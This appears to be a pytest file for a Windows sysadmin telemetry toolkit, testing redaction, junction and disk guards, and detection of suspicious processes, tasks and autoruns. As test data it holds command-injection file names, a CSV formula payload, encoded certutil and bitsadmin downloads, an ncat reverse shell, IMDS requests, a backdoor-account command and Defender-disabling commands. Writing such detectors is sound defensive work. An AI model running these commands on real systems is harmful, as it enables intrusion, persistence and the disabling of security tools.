    t_res = sti.execute_scheduled_task_inspector(tasks_override=sti.query_windows_scheduled_tasks())
    assert t_res["suspicious_count"] == 1
    assert "bitsadmin /transfer" in (t_res["suspicious_tasks"][0].get("decoded_payload") or "")

    ps_res = execute_process_sentinel(
        processes_override=[{"image": "powershell.exe", "pid": 999, "mem_mb": 12.0, "command_line": f"powershell -e`c {b64_cmd}"}]
    )
    assert ps_res["anomalous_count"] == 1
    assert "powershell -ec" in ps_res["anomalous_processes"][0]["matched_patterns"]
    with pytest.raises(ValueError):
        execute_process_sentinel(mem_mb_threshold=float("nan"), processes_override=[])


def test_cycle_287_privacy_parens_junction_safety_disk_guard_service_and_telemetry(tmp_path, monkeypatch, capsys):
    """Verify Cycle #287 privacy parens/SG., junction metacharacter+path guards, disk guard reparse+validation, service & telemetry hygiene."""
    import socket
    from sysadmin_telemetry.tools import env_diagnostic_collector as edc
    from sysadmin_telemetry.tools import service_watchdog as sw
    from sysadmin_telemetry.tools import system_telemetry_reporter as str_mod
    from sysadmin_telemetry.tools._privacy import sanitize_command_string
    from sysadmin_telemetry.tools.ntfs_junction_manager import (
        create_directory_junction,
        list_junctions_in_directory,
    )

    # 1. Parenthesized privacy boundaries & 8-char-prefix SendGrid masking
    sample = (
        "(Authorization: Bearer tok_paren_99) (password=pass_kv_77) "
        "(/home/alice) (C:\\Users\\alice) sg=SG.abc12345.xyz1234567"
    )
    cleaned = sanitize_command_string(sample)
    assert sanitize_command_string(cleaned) == cleaned
    for leak in ("tok_paren_99", "pass_kv_77", "alice", "abc12345", "xyz1234567"):
        assert leak not in cleaned
    assert "(Authorization: Bearer [REDACTED-SECRET])" in cleaned
    assert "(password=[REDACTED-SECRET])" in cleaned
    assert "(/home/[REDACTED-USER])" in cleaned
    assert "(C:\\Users\\[REDACTED-USER])" in cleaned
    assert "sg=[REDACTED-SECRET]" in cleaned
    assert edc.redact_sensitive_value("SG_KEY", "SG.abc12345.xyz1234567") == "********"

    # 2. NTFS junction manager blocks cmd metacharacters/CRLF and redacts returned paths
    bad_j1 = create_directory_junction(str(tmp_path / "bad&calc"), str(tmp_path))
    bad_j2 = create_directory_junction(str(tmp_path / "oklink"), str(tmp_path) + "|whoami")
    assert bad_j1["status"] == "error"
    assert bad_j2["status"] == "error"

    target_dir = tmp_path / "real_target"
    target_dir.mkdir()
    big_outside = target_dir / "outside_huge.bin"
    big_outside.write_bytes(b"A" * 4096)

    scan_dir = tmp_path / "disk_root"
    scan_dir.mkdir()
    dup1 = scan_dir / "dup1.bin"
    dup2 = scan_dir / "dup2.bin"
    dup1.write_bytes(b"B" * 2048)
    dup2.write_bytes(b"B" * 2048)

    j_link = scan_dir / "ext_junction"
    j_ok = create_directory_junction(str(j_link), str(target_dir))
    assert j_ok["status"] == "success"
    listed = list_junctions_in_directory(str(scan_dir))
    assert len(listed) == 1
    verify_res = execute_ntfs_junction_manager(action="verify", link_path=str(j_link))
    assert verify_res["exists"] is True
    if "\\users\\" in str(tmp_path).lower():
        assert "[REDACTED-USER]" in j_ok["link"]
        assert "[REDACTED-USER]" in listed[0]["path"]
        assert "[REDACTED-USER]" in verify_res["path"]

    # 3. Disk space guard validates args, prunes junctions cleanly, and redacts user paths
    for bad_mb in (float("nan"), -1.0, True):
        with pytest.raises(ValueError):
            execute_disk_space_guard(target_path=str(scan_dir), size_threshold_mb=bad_mb)  # type: ignore[arg-type]
    for bad_depth in (-1, True):
        with pytest.raises(ValueError):
            execute_disk_space_guard(target_path=str(scan_dir), max_scan_depth=bad_depth)  # type: ignore[arg-type]

    dg_res = execute_disk_space_guard(target_path=str(scan_dir), size_threshold_mb=0.001)
    assert dg_res["large_files_count"] == 2
    assert dg_res["duplicate_sets_count"] == 1
    assert all("outside_huge.bin" not in lf["path"] for lf in dg_res["large_files"])
    if "\\users\\" in str(tmp_path).lower():
        assert "[REDACTED-USER]" in dg_res["mount"]["mount_path"]
        assert "[REDACTED-USER]" in dg_res["large_files"][0]["path"]
        assert "[REDACTED-USER]" in dg_res["duplicate_sets"][0]["files"][0]

    # 4. Service watchdog rejects non-str names with ValueError & redacts stderr errors
    with pytest.raises(ValueError):
        sw.validate_service_name(True)  # type: ignore[arg-type]
    with pytest.raises(ValueError):
        sw.validate_service_name(123)  # type: ignore[arg-type]
    assert sw.main(["--services", r"C:\Users\alice\bad svc"]) == 1
    assert "alice" not in capsys.readouterr().err

    # 5. Telemetry reporter accurate local/public IPv4+IPv6 redaction & CSV formula neutralization
    assert str_mod.redact_ip_address("10.0.0.5") == "10.0.0.5"
    assert str_mod.redact_ip_address("fd12::1") == "fd12::1"
    assert str_mod.redact_ip_address("10.0.0.999") == "[REDACTED-IP]"
    assert str_mod.redact_ip_address("203.0.113.5") == "[REDACTED-IP]"
    assert str_mod.redact_ip_address("2001:4860:4860::8888") == "[REDACTED-IP]"

    monkeypatch.setattr(socket, "gethostname", lambda: "=CMD|'/C calc'!A0")
    csv_out = tmp_path / "telemetry.csv"
    t_res = execute_system_telemetry_reporter(output_format="csv", output_path=str(csv_out))
    csv_text = csv_out.read_text(encoding="utf-8")
    assert "Hostname,'=CMD|" in csv_text
    if "\\users\\" in str(tmp_path).lower():
        assert "[REDACTED-USER]" in (t_res["output_path"] or "")


def test_cycle315_privacy_0_8_query_at_cleaner_junction_root_csv_eq_quotes_and_guards(tmp_path, monkeypatch):
    """Verify Cycle #315 0.0.0.0/8, ?email=@ boundary, cleaner top-level junction guard, -enc=/:/'', CSV whitespace formula, and path/control guards."""
    import base64
    from sysadmin_telemetry.tools import (
        env_diagnostic_collector as edc,
        service_watchdog as sw,
        system_telemetry_reporter as str_mod,
    )
    from sysadmin_telemetry.tools import _privacy as priv_mod
    from sysadmin_telemetry.tools.ntfs_junction_manager import create_directory_junction

    # 1. 0.0.0.0/8 local IP + ?email=@ / #frag=@ boundary preservation
    assert priv_mod.is_local_ip("0.1.2.3") is True
    q_url = "https://portal.example.org/auth?email=alice@corp.test#contact=bob@corp.test"
    assert priv_mod.sanitize_command_string(q_url) == q_url
    assert priv_mod.sanitize_command_string("https://u:sec@203.0.113.5/p?email=ok@x.test") == (
        "https://[REDACTED-SECRET]@[REDACTED-IP]/p?email=ok@x.test"
    )

    # 2. Cleaner refuses traversing top-level junction root & disk_space_guard rejects junction root
    real_dir = tmp_path / "vital_root"
    real_dir.mkdir()
    precious = real_dir / "precious.dat"
    precious.write_text("keep-me", encoding="utf-8")
    root_j = tmp_path / "root_junction"
    assert create_directory_junction(str(root_j), str(real_dir))["status"] == "success"

    cleaner_res = execute_win_turbo_cleaner(dry_run=False, paths=[str(root_j)])
    assert cleaner_res["skipped_items_count"] >= 1
    assert cleaner_res["actioned_items_count"] == 0
    assert precious.exists() and precious.read_text(encoding="utf-8") == "keep-me"

    with pytest.raises(ValueError, match="junction|reparse|symlink"):
        execute_disk_space_guard(target_path=str(root_j), size_threshold_mb=0.001)
    with pytest.raises(ValueError):
        execute_win_turbo_cleaner(dry_run=True, paths=["bad\tdir"])

    # 3. Junction manager rejects tab/quotes & unsupported action
    assert create_directory_junction(str(tmp_path / "bad\tlnk"), str(real_dir))["status"] == "error"
    assert execute_ntfs_junction_manager(action="delete")["status"] == "error"

    # 4. Telemetry CSV leading whitespace formula neutralization, LOCALHOST case, format validation & symlink output guard
    assert str_mod.redact_ip_address(" LOCALHOST ") == " LOCALHOST "
    assert str_mod._csv_safe_cell(" =CMD|calc") == "' =CMD|calc"
    assert str_mod._csv_safe_cell("\t=1+1") == "'\t=1+1"
    with pytest.raises(ValueError, match="Unsupported output_format"):
        str_mod.execute_system_telemetry_reporter(output_format="xml")

    out_sym = tmp_path / "link.json"
    monkeypatch.setattr(priv_mod.os.path, "islink", lambda p: str(p).endswith("link.json"))
    with pytest.raises(ValueError, match="symlink/reparse"):
        str_mod.execute_system_telemetry_reporter(output_format="json", output_path=str(out_sym))
    with pytest.raises(ValueError, match="symlink/reparse"):
        edc.execute_env_diagnostic_collector(output_file=str(out_sym))
    monkeypatch.undo()
    with pytest.raises(ValueError, match="symlink/reparse"):
        str_mod.execute_system_telemetry_reporter(output_format="json", output_path=str(root_j / "child.json"))
    assert edc.redact_sensitive_value("USER", "abdelrahman") == "********"

    # 5. Process sentinel, scheduled tasks & autorun detect -enc=/:/empty-quote evasion & survive NaN/str mem_mb
    b64_ev = base64.b64encode("certutil -urlcache https://example.com/a.bin".encode("utf-16-le")).decode("ascii")
    ps_res = execute_process_sentinel(
        processes_override=[
            {"image": "powershell.exe", "pid": 1001, "mem_mb": "N/A", "command_line": f'p""owershell -enc={b64_ev}'},
            {"image": "cmd.exe", "pid": 1002, "mem_mb": float("nan"), "command_line": "ce''rtutil -urlcache ok"},
        ]
    )
    assert ps_res["anomalous_count"] == 2
    t_res = execute_scheduled_task_inspector(
        tasks_override=[{"name": "\\Custom\\QuoteEq", "action": f"powershell -enc:{b64_ev}", "status": "Ready", "next_run": "N/A"}]
    )
    assert t_res["suspicious_count"] == 1
    assert "certutil -urlcache" in (t_res["suspicious_tasks"][0].get("decoded_payload") or "")
    auto_res = execute_autorun_persistence_guard(
        registry_override=[{"hive": "HKCU_Run", "name": "Q", "command": "cmd /c c''e\"\"rtutil -urlcache"}],
        startup_override=[],
    )
    assert auto_res["flagged_suspicious_count"] == 1

    # 6. Service & event log validators block pre-strip tab/control chars
    with pytest.raises(ValueError):
        sw.validate_service_name("Spooler\t")
    with pytest.raises(ValueError):
        execute_event_log_auditor(log_name="System\t")


def test_cycle332_reparse_tag_precision_secret_kv_junction_ctl_disk_dir_dsn_and_event_bounds(tmp_path, monkeypatch):
    """Verify Cycle #332 OneDrive-safe reparse tags, extended KV/DSN secrets, fsync atomic I/O, junction verify/list ctl checks, startup symlinks, disk non-dir & depth caps, and event caps."""
    import os
    from types import SimpleNamespace
    from sysadmin_telemetry.tools import (
        autorun_persistence_guard as apg,
        disk_space_guard as dsg,
        env_diagnostic_collector as edc,
        event_log_auditor as ela,
        ntfs_junction_manager as njm,
        system_telemetry_reporter as str_mod,
        win_turbo_cleaner as wtc,
    )
    from sysadmin_telemetry.tools import _privacy as priv_mod

    # 1. Extended KV secrets, OneDrive reparse tag precision, atomic fsync check, and DSN secret redaction
    raw_kv = "x_auth_token=tok_sa99 db_password=db_sa88 proxy_pass=px_sa77 smtp_password=sm_sa66"
    scrubbed = priv_mod.sanitize_command_string(raw_kv)
    assert priv_mod.sanitize_command_string(scrubbed) == scrubbed
    for secret in ("tok_sa99", "db_sa88", "px_sa77", "sm_sa66"):
        assert secret not in scrubbed

    monkeypatch.setattr(os.path, "islink", lambda _p: False)
    monkeypatch.setattr(os, "lstat", lambda _p: SimpleNamespace(st_mode=0, st_file_attributes=0x400, st_reparse_tag=0xA0000003))
    assert priv_mod.is_symlink_or_reparse(tmp_path / "junction") is True
    monkeypatch.setattr(os, "lstat", lambda _p: SimpleNamespace(st_mode=0, st_file_attributes=0x400, st_reparse_tag=0x9000101A))
    assert priv_mod.is_symlink_or_reparse(tmp_path / "onedrive_file") is False
    monkeypatch.undo()

    assert edc.redact_sensitive_value("CACHE_URL", "redis://:redis_pw_99@127.0.0.1:6379") == "********"
    assert edc.redact_sensitive_value("PG_CON", "postgresql://ops:pg_pw_88@db.example:5432/app") == "********"
    assert str_mod.redact_ip_address(123) == "[REDACTED-IP]"  # type: ignore[arg-type]

    # 2. Disk guard rejects file/non-dir target_path and excessive max_scan_depth (>64)
    sample_file = tmp_path / "not_a_dir.bin"
    sample_file.write_bytes(b"hello")
    with pytest.raises(FileNotFoundError):
        dsg.execute_disk_space_guard(target_path=str(sample_file))
    with pytest.raises(ValueError, match="between 0 and 64"):
        dsg.execute_disk_space_guard(target_path=str(tmp_path), max_scan_depth=100)

    # 3. Cleaner rejects non-sequence paths cleanly
    with pytest.raises(ValueError, match="sequence"):
        wtc.execute_win_turbo_cleaner(dry_run=True, paths="C:\\Temp")  # type: ignore[arg-type]

    # 4. Junction manager verify/list control-char validation + benign reparse tag exclusion
    assert njm.execute_ntfs_junction_manager(action="verify", link_path="bad\x00link")["status"] == "error"
    assert njm.execute_ntfs_junction_manager(action="list", scan_dir="bad\ndir")["status"] == "error"

    fake_entry = SimpleNamespace(
        name="OneDriveFolder",
        path=str(tmp_path / "OneDriveFolder"),
        is_dir=lambda follow_symlinks=False: True,
        is_symlink=lambda: False,
        stat=lambda follow_symlinks=False: SimpleNamespace(st_file_attributes=0x400, st_reparse_tag=0x9000101A),
    )

    class _FakeScanDir:
        def __enter__(self):
            return [fake_entry]

        def __exit__(self, *args):
            return False

    monkeypatch.setattr(os, "scandir", lambda _p: _FakeScanDir())
    assert njm.list_junctions_in_directory(str(tmp_path)) == []

    # 5. Autorun skips symlinked startup file & Event log bounds max_events / filter_level
    startup_dir = tmp_path / "startup"
    startup_dir.mkdir()
    bad_ln = startup_dir / "link.bat"
    bad_ln.write_text("cmd.exe /c whoami", encoding="utf-8")
    monkeypatch.setattr(apg.os.path, "expandvars", lambda _p: str(startup_dir))
    monkeypatch.setattr(apg, "is_symlink_or_reparse", lambda p: os.path.abspath(p) == os.path.abspath(str(bad_ln)))
    assert apg.scan_startup_folders() == []

    with pytest.raises(ValueError, match="between 1 and 10000"):
        ela.execute_event_log_auditor(max_events=50000, events_override=[])
    with pytest.raises(ValueError, match="control characters"):
        ela.execute_event_log_auditor(filter_level="Error\x00", events_override=[])


def test_cycle359_nonnumeric_port_extended_secrets_ancestor_guards_and_autorun_rules(
    tmp_path, monkeypatch
):
    import os
    import stat
    from types import SimpleNamespace
    import sysadmin_telemetry.tools._privacy as priv
    import sysadmin_telemetry.tools.autorun_persistence_guard as apg
    import sysadmin_telemetry.tools.disk_space_guard as dsg
    import sysadmin_telemetry.tools.win_turbo_cleaner as wtc

    # 1. nonnumeric port + extended secrets + non-str guards + idempotency
    raw = (
        "InvalidURL: nonnumeric port: 'alice:SuperPass99@198.51.100.42' "
        "session_token=s1 id_token=i2 csrf_token=c3 X-CSRF-Token: xc4 X-Auth-Token: xa5"
    )
    once = priv.sanitize_command_string(raw)
    for leak in ("alice", "SuperPass99", "198.51.100.42", "s1", "i2", "c3", "xc4", "xa5"):
        assert leak not in once
    assert "[REDACTED-IP]" in once
    assert "[REDACTED-SECRET]" in once
    assert priv.sanitize_command_string(once) == once
    assert priv.sanitize_command_string(None) == ""  # type: ignore[arg-type]
    assert priv.sanitize_command_string(12345) == "12345"  # type: ignore[arg-type]
    assert priv.redact_public_ips_in_text(None) == ""  # type: ignore[arg-type]
    assert priv.is_local_ip(None) is False  # type: ignore[arg-type]

    # 2. Autorun URI/revshell rules (search-ms: + ncat/socat) + non-str safety
    assert apg._evaluate_command_risk(None) == []  # type: ignore[arg-type]
    assert any("URI handler" in r for _, r in apg._evaluate_command_risk("search-ms:crumb=location:http://198.51.100.5/share"))
    assert any("reverse-shell" in r for _, r in apg._evaluate_command_risk("ncat.exe -e cmd.exe 198.51.100.5 4444"))

    # 3. Ancestor NTFS junction guards across atomic_write_text, disk_space_guard, win_turbo_cleaner, and autorun startup scan
    parent_dir = tmp_path / "sys_parent"
    sub_dir = parent_dir / "nested"
    sub_dir.mkdir(parents=True)
    (sub_dir / "cache.tmp").write_text("junk", encoding="utf-8")
    out_file = sub_dir / "diag.json"
    assert priv.has_symlink_or_reparse_ancestor(out_file) is False

    real_lstat = os.lstat

    def _onedrive_lstat(path_arg, *args, **kwargs):
        if os.fspath(path_arg) == str(parent_dir):
            return SimpleNamespace(st_mode=stat.S_IFDIR | 0o755, st_file_attributes=0x400, st_reparse_tag=0x9000101A)
        return real_lstat(path_arg, *args, **kwargs)

    with monkeypatch.context() as mp:
        mp.setattr(os, "lstat", _onedrive_lstat)
        assert priv.has_symlink_or_reparse_ancestor(out_file) is False

    def _junction_parent_lstat(path_arg, *args, **kwargs):
        if os.fspath(path_arg) == str(parent_dir):
            return SimpleNamespace(st_mode=stat.S_IFDIR | 0o755, st_file_attributes=0x400, st_reparse_tag=0xA0000003)
        return real_lstat(path_arg, *args, **kwargs)

    with monkeypatch.context() as mp:
        mp.setattr(os, "lstat", _junction_parent_lstat)
        assert priv.has_symlink_or_reparse_ancestor(out_file) is True
        with pytest.raises(ValueError, match="symlink/reparse"):
            priv.atomic_write_text(str(out_file), "{}")
        with pytest.raises(ValueError, match="symlink/reparse"):
            dsg.execute_disk_space_guard(target_path=str(sub_dir))
        clean_res = wtc.execute_win_turbo_cleaner(dry_run=True, paths=[str(sub_dir)])
        assert clean_res["scanned_directories"] == []
        assert clean_res["total_scanned_items"] == 0
        assert clean_res["skipped_items_count"] == 1
        mp.setattr(apg.os.path, "expandvars", lambda _p: str(sub_dir))
        assert apg.scan_startup_folders() == []


def test_cycle387_zone_ipv6_xsrf_autorun_imds_service_and_non_str_ps_guards() -> None:
    """Verify %zone IPv6 + XSRF scrubbing, IMDS/account/service autorun rules, and non-str PS decode guards."""
    import sysadmin_telemetry.tools._privacy as priv
    import sysadmin_telemetry.tools.autorun_persistence_guard as apg
    import sysadmin_telemetry.tools.process_sentinel as ps

    sample = "v6=[2001:db8::1%eth0] bare=2001:db8::2%wlan0 lan=[fe80::1%eth0] X-XSRF-Token: xsrfSec1 csrftoken=csrfTok2 x_xsrf_token=xTok3"
    once = priv.sanitize_command_string(sample)
    assert once == priv.sanitize_command_string(once)
    assert "[[REDACTED-IP]" not in once
    assert "v6=[REDACTED-IP]" in once
    assert "bare=[REDACTED-IP]" in once
    assert "lan=[fe80::1%eth0]" in once
    for leak in ("2001:db8::1", "2001:db8::2", "xsrfSec1", "csrfTok2", "xTok3"):
        assert leak not in once

    assert any("service binary" in r for _, r in apg._evaluate_command_risk("sc.exe create EvilSvc binPath= C:\\App\\svc.exe"))
    assert any("service binary" in r for _, r in apg._evaluate_command_risk("net user backdoor Pass123! /add"))
    assert any("metadata (IMDS)" in r for _, r in apg._evaluate_command_risk("powershell -c irm http://168.63.129.16/machine"))
    assert any("metadata (IMDS)" in r for _, r in apg._evaluate_command_risk("curl http://192.0.0.192/opc/v2/instance/"))

    assert ps._normalize_obfuscated_cmdline(12345) == ""  # type: ignore[arg-type]
    assert ps._decode_encoded_ps(12345) is None  # type: ignore[arg-type]


def test_cycle_411_apikey_stat_toctou_disk_root_env_auth_service_seq_and_ps_prefixes(tmp_path, monkeypatch) -> None:
    """Verify ApiKey/Api-Key scrubbing, stat guard, ancestor TOCTOU in atomic write, drive-root depth=0, env auth values, str service_names rejection, and PS -encode/-encod/-encoded detection."""
    import base64
    from types import SimpleNamespace
    import sysadmin_telemetry.tools._privacy as priv
    import sysadmin_telemetry.tools.autorun_persistence_guard as apg
    import sysadmin_telemetry.tools.disk_space_guard as dsg
    import sysadmin_telemetry.tools.env_diagnostic_collector as edc
    import sysadmin_telemetry.tools.process_sentinel as ps
    import sysadmin_telemetry.tools.scheduled_task_inspector as sti
    import sysadmin_telemetry.tools.service_watchdog as sw

    # 1. ApiKey / Api-Key scrubbing + idempotence + minimal stat mock without st_mode + pre-replace ancestor TOCTOU
    sample = (
        "Authorization: ApiKey Secret~Key_987654 "
        "Proxy-Authorization: Api-Key Proxy~Secret_1234 "
        "standalone ApiKey standAlone~Key12345 "
        "--api-key cliSecret99"
    )
    once = priv.sanitize_command_string(sample)
    assert once == priv.sanitize_command_string(once)
    for leak in ("Secret~Key_987654", "Proxy~Secret_1234", "standAlone~Key12345", "cliSecret99"):
        assert leak not in once

    probe = tmp_path / "p.txt"
    probe.write_text("ok", encoding="utf-8")
    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(os, "lstat", lambda _p: SimpleNamespace(st_file_attributes=0))
        assert priv.is_symlink_or_reparse(probe) is False

    toctou_out = tmp_path / "sub" / "out.json"
    toctou_out.parent.mkdir(parents=True)
    call_count = {"n": 0}
    real_has_anc = priv.has_symlink_or_reparse_ancestor

    def _toctou_anc(p):
        call_count["n"] += 1
        if str(p).endswith("out.json") and call_count["n"] >= 3:
            return True
        return real_has_anc(p)

    with monkeypatch.context() as mp:
        mp.setattr(priv, "has_symlink_or_reparse_ancestor", _toctou_anc)
        with pytest.raises(ValueError, match="symlink/reparse"):
            priv.atomic_write_text(str(toctou_out), "{}")

    # 2. Disk Space Guard: Windows drive root "C:\\" at max_scan_depth=0 + symlink skip before hashing duplicates
    root_drive = "C:\\" if os.name == "nt" else "/"
    big_a = tmp_path / "dup_a.bin"
    big_b = tmp_path / "dup_b.bin"
    payload = b"X" * 2048
    big_a.write_bytes(payload)
    big_b.write_bytes(payload)
    with monkeypatch.context() as mp:
        mp.setattr(dsg.os.path, "abspath", lambda p: root_drive if p == root_drive else os.path.abspath.__wrapped__(p) if hasattr(os.path.abspath, "__wrapped__") else p)
        mp.setattr(dsg.os.path, "isdir", lambda p: True if p == root_drive else False)
        mp.setattr(dsg, "has_symlink_or_reparse_ancestor", lambda _p: False)
        mp.setattr(dsg, "_is_reparse_or_symlink_path", lambda _p: False)
        mp.setattr(dsg.shutil, "disk_usage", lambda _p: (1000, 400, 600))
        mp.setattr(dsg.os, "walk", lambda _p, followlinks=False: [(root_drive, ["Windows"], ["pagefile.sys"])])
        mp.setattr(dsg.os, "lstat", lambda _p: SimpleNamespace(st_size=2 * 1024 * 1024))
        root_res = dsg.execute_disk_space_guard(target_path=root_drive, size_threshold_mb=1.0, find_duplicates=False, max_scan_depth=0)
        assert root_res["large_files_count"] == 1

    with monkeypatch.context() as mp:
        mp.setattr(dsg, "_is_reparse_or_symlink_path", lambda p: p == str(big_b))
        dup_res = dsg.execute_disk_space_guard(target_path=str(tmp_path), size_threshold_mb=10.0, find_duplicates=True, max_scan_depth=1)
        assert dup_res["duplicate_sets_count"] == 0

    # 3. Environment collector value-based Bearer/Basic/ApiKey/Api-Key masking
    assert edc.redact_sensitive_value("CUSTOM_HDR", "ApiKey tok~123456789") == "********"
    assert edc.redact_sensitive_value("PROXY_HDR", "bearer abc/def+ghi=12345") == "********"

    # 4. Service watchdog rejects scalar str service_names
    with pytest.raises(ValueError, match="sequence"):
        sw.execute_service_watchdog(service_names="Spooler")  # type: ignore[arg-type]

    # 5. Full PowerShell -encode/-encod/-encoded prefix detection & decoding
    cmd_b64 = base64.b64encode("Write-Host hello".encode("utf-16-le")).decode("ascii")
    assert any("Base64-encoded PowerShell" in r for _, r in apg._evaluate_command_risk(f"powershell.exe -encode {cmd_b64}"))
    sti_res = sti.execute_scheduled_task_inspector(tasks_override=[{"name": "\\T", "action": f"powershell.exe -encod {cmd_b64}", "status": "Ready", "next_run": "N/A"}])
    assert sti_res["suspicious_count"] == 1
    ps_res = ps.execute_process_sentinel(processes_override=[{"image": "powershell.exe", "pid": 42, "mem_mb": 10.0, "command_line": f"powershell.exe -encoded {cmd_b64}"}])
    assert ps_res["telemetry_source"] == "custom_input"
    assert ps_res["high_memory_processes"] == []
    assert "Write-Host hello" in (ps._decode_encoded_ps(f"powershell.exe -encoded {cmd_b64}") or "")


def test_cycle_435_cli_flag_guards_non_secret_fail_closed_and_disk_toctou(tmp_path, monkeypatch) -> None:
    """Verify hyphenated prose preservation, single/double CLI flag scrubbing, env collector guard, fail-closed lstat, and TOCTOU/S_ISREG disk hashing."""
    import os
    import stat as stat_mod
    from types import SimpleNamespace
    import sysadmin_telemetry.tools._privacy as priv
    from sysadmin_telemetry.tools import (
        autorun_persistence_guard as apg,
        disk_space_guard as dsg,
        env_diagnostic_collector as edc,
    )

    sample = (
        "prose: non-bearer header, non-basic item, non-token value, non-api-key header, non-secret value | "
        "-api-key cliTok1 -token=cliTok2 --secret cliTok3 token=ApiKey Secret~Auth99"
    )
    once = priv.sanitize_command_string(sample)
    assert once == priv.sanitize_command_string(once)
    for kept in ("non-bearer header", "non-basic item", "non-token value", "non-api-key header", "non-secret value", "token=ApiKey [REDACTED-SECRET]"):
        assert kept in once
    for leak in ("cliTok1", "cliTok2", "cliTok3", "Secret~Auth99"):
        assert leak not in once

    assert edc.redact_sensitive_value("NOTE", "non-token somethingLong123") == "non-token somethingLong123"
    assert edc.redact_sensitive_value("NOTE", "non-api-key valueLong1234") == "non-api-key valueLong1234"
    assert edc.redact_sensitive_value("NOTE", "ApiKey realSecret12345") == "********"

    assert priv.is_symlink_or_reparse(None) is True
    assert priv.is_symlink_or_reparse("   ") is True
    assert priv.is_symlink_or_reparse("bad\x00path") is True
    assert priv.is_symlink_or_reparse(tmp_path / "missing_target.json") is False

    target_bin = tmp_path / "target.bin"
    target_bin.write_bytes(b"Z" * 2048)

    with monkeypatch.context() as mp:
        mp.setattr(os, "lstat", lambda _p: (_ for _ in ()).throw(PermissionError("denied")))
        assert priv.is_symlink_or_reparse(target_bin) is True

    fifo_stub = SimpleNamespace(st_mode=stat_mod.S_IFIFO | 0o600, st_file_attributes=0, st_ino=11, st_dev=1, st_size=2048)
    reg_stub = SimpleNamespace(st_mode=stat_mod.S_IFREG | 0o644, st_file_attributes=0, st_ino=22, st_dev=1, st_size=2048)

    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(dsg, "_is_reparse_or_symlink_path", lambda _p: False)
        mp.setattr(dsg, "has_symlink_or_reparse_ancestor", lambda _p: False)
        mp.setattr(priv, "is_symlink_or_reparse", lambda _p: False)
        mp.setattr(priv, "has_symlink_or_reparse_ancestor", lambda _p: False)
        mp.setattr(os, "lstat", lambda _p: fifo_stub)
        assert dsg.hash_file_sha256(str(target_bin)) is None
        res_fifo = dsg.execute_disk_space_guard(target_path=str(tmp_path), size_threshold_mb=0.0, find_duplicates=True, max_scan_depth=1)
        assert res_fifo["large_files_count"] == 0

    with monkeypatch.context() as mp:
        mp.setattr(os.path, "islink", lambda _p: False)
        mp.setattr(dsg, "_is_reparse_or_symlink_path", lambda _p: False)
        mp.setattr(dsg, "has_symlink_or_reparse_ancestor", lambda _p: False)
        mp.setattr(priv, "is_symlink_or_reparse", lambda _p: False)
        mp.setattr(priv, "has_symlink_or_reparse_ancestor", lambda _p: False)
        mp.setattr(os, "lstat", lambda _p: reg_stub)
        mp.setattr(os, "fstat", lambda _fd: SimpleNamespace(st_mode=stat_mod.S_IFREG | 0o644, st_ino=999, st_dev=1, st_size=2048))
        assert dsg.hash_file_sha256(str(target_bin)) is None

    startup_dir = tmp_path / "Startup"
    startup_dir.mkdir()
    (startup_dir / "legit.lnk").write_text("ok", encoding="utf-8")
    (startup_dir / "fifo.lnk").write_text("bad", encoding="utf-8")
    with monkeypatch.context() as mp:
        mp.setattr(apg.os.path, "expandvars", lambda _s: str(startup_dir))
        mp.setattr(apg, "is_symlink_or_reparse", lambda _p: False)
        mp.setattr(apg, "has_symlink_or_reparse_ancestor", lambda _p: False)
        mp.setattr(apg.os, "lstat", lambda p: fifo_stub if str(p).endswith("fifo.lnk") else reg_stub)
        startup_entries = apg.scan_startup_folders()
        names = [e["filename"] for e in startup_entries]
        assert "legit.lnk" in names
        assert "fifo.lnk" not in names


def test_cycle_460_hyphen_bearer_kv_defender_tamper_rules_and_event_ids() -> None:
    """Verify hyphenated prose preservation, non-secret KV guard, env token-shape redaction, expanded Defender/registry tamper rules, and events 5010/5012/4697."""
    import sysadmin_telemetry.tools._privacy as priv
    from sysadmin_telemetry.tools import (
        autorun_persistence_guard as apg,
        env_diagnostic_collector as edc,
        event_log_auditor as ela,
        process_sentinel as ps,
        scheduled_task_inspector as sti,
    )

    sample = (
        "notes: non-bearer check-up, basic check-up complete, token pre-flight passed, "
        "apikey rotation schedule, api-key read-only mode, non-secret=keepme, non-token=safe | "
        "real node[foo-Bearer tokNode88] Basic Secret-Auth99 Api-Key ab_cd12 secret=topSecret12"
    )
    once = priv.sanitize_command_string(sample)
    assert once == priv.sanitize_command_string(once)
    for kept in (
        "non-bearer check-up",
        "basic check-up complete",
        "token pre-flight passed",
        "apikey rotation schedule",
        "api-key read-only mode",
        "non-secret=keepme",
        "non-token=safe",
    ):
        assert kept in once
    for secret in ("tokNode88", "Secret-Auth99", "ab_cd12", "topSecret12"):
        assert secret not in once

    assert edc.redact_sensitive_value("NOTE", "token explanation only") == "token explanation only"
    assert edc.redact_sensitive_value("NOTE", "basic check-up mode") == "basic check-up mode"
    assert edc.redact_sensitive_value("NOTE", "Token realSecret12345") == "********"
    assert edc.redact_sensitive_value("NOTE", "Basic dXNlcjpwYXNzd29yZA==") == "********"

    defender_cmds = [
        r"powershell.exe -NoProfile -Command Set-MpPreference -DisableIOAVProtection $true",
        r"powershell.exe -NoProfile -Command Set-MpPreference -DisableArchiveScanning $true",
        r"powershell.exe -NoProfile -Command Add-MpPreference -ExclusionExtension .ps1",
        r'reg.exe add "HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Real-Time Protection" /v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f',
    ]
    for cmd_text in defender_cmds:
        reasons = apg._evaluate_command_risk(cmd_text)
        assert any("Defender" in desc for _, desc in reasons), cmd_text

    task_res = sti.execute_scheduled_task_inspector(
        tasks_override=[
            {"name": f"\\CustomTask{i}", "action": cmd_text, "status": "Ready", "next_run": "N/A"}
            for i, cmd_text in enumerate(defender_cmds)
        ]
    )
    assert task_res["suspicious_count"] == len(defender_cmds)

    ps_res = ps.execute_process_sentinel(
        processes_override=[
            {"image": "powershell.exe", "pid": 401, "mem_mb": 12.0, "command_line": "powershell.exe -Command Set-MpPreference -DisableIOAVProtection $true"},
            {"image": "wbadmin.exe", "pid": 402, "mem_mb": 8.0, "command_line": "wbadmin.exe delete systemstatebackup"},
        ]
    )
    assert ps_res["anomalous_count"] == 2

    ev_res = ela.execute_event_log_auditor(
        log_name="Security",
        events_override=[
            {"Event ID": "5010", "Level": "Information", "Message": "Scanning for spyware disabled"},
            {"Event ID": "5012", "Level": "Information", "Message": "Scanning for viruses disabled"},
